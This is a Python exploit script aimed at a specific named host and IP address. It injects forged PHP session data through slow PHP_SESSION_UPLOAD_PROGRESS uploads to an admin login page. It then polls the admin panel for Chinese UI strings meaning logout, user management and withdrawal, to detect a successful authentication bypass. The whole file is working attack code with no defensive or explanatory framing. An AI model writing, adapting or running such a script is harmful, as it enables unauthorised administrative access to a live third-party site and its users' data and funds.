import http.client,ssl,threading,time,uuid
HOST='mining.aipopo.click'; IP='134.122.128.29'; CTX=ssl._create_unverified_context()
base='admin_id|i:1;admin_logged_in|b:1;is_admin|b:1;logged_in|b:1;loggedin|b:1;authenticated|b:1;auth|b:1;admin_user|s:5:"admin";admin_username|s:5:"admin";username|s:5:"admin";user|s:5:"admin";role|s:5:"admin";uid|i:1;user_id|i:1;'
keys=[
 'x|s:1:"1";'+base+'junk',
 'x|s:1:"1";admin|b:1;'+base+'junk',
 'x|s:1:"1";admin|a:3:{s:2:"id";i:1;s:8:"username";s:5:"admin";s:5:"login";b:1;}'+base+'junk',
]
def slow(sid,key,out):
 try:
  c=http.client.HTTPSConnection(IP,443,context=CTX,timeout=20); b='----x'+uuid.uuid4().hex
  pre=(f'--{b}\r\nContent-Disposition: form-data; name="PHP_SESSION_UPLOAD_PROGRESS"\r\n\r\n{key}\r\n--{b}\r\nContent-Disposition: form-data; name="file"; filename="a.bin"\r\nContent-Type: application/octet-stream\r\n\r\n').encode(); post=f'\r\n--{b}--\r\n'.encode(); sz=4*1024*1024; total=len(pre)+sz+len(post)
  c.putrequest('POST','/admin/login.php',skip_host=True); c.putheader('Host',HOST); c.putheader('Cookie','PHPSESSID='+sid); c.putheader('Content-Type','multipart/form-data; boundary='+b); c.putheader('Content-Length',str(total)); c.endheaders(); c.send(pre)
  ch=b'Q'*(256*1024)
  for _ in range(16): c.send(ch); time.sleep(.3)
  c.send(post); r=c.getresponse(); out.append(('post',r.status)); r.read(); c.close()
 except Exception as e: out.append(('err',str(e)[:80]))
def get(path,sid):
 try:
  c=http.client.HTTPSConnection(IP,443,context=CTX,timeout=8); c.request('GET',path,headers={'Host':HOST,'Cookie':'PHPSESSID='+sid}); r=c.getresponse(); d=r.read().decode(errors='replace'); l=r.getheader('location',''); c.close(); return r.status,l,d
 except Exception as e: return -1,'',str(e)
threads=[]
for i,k in enumerate(keys):
 sid='s'+uuid.uuid4().hex[:16]; out=[]; t=threading.Thread(target=slow,args=(sid,k,out),daemon=True); t.start(); threads.append((sid,t,out))
time.sleep(.6)
for rnd in range(8):
 for i,(sid,t,out) in enumerate(threads):
  st,loc,body=get('/admin/index.php',sid); print('POLL',rnd,i,st,loc,len(body),('退出' in body or '用户管理' in body or '提现' in body),flush=True)
  if st==200 and ('退出' in body or '用户管理' in body or '提现' in body): print('BYPASS',i,sid,body[:200].replace('\n',' '),flush=True)
 time.sleep(.5)
for sid,t,out in threads: t.join(timeout=1); print('POSTRES',out,flush=True)
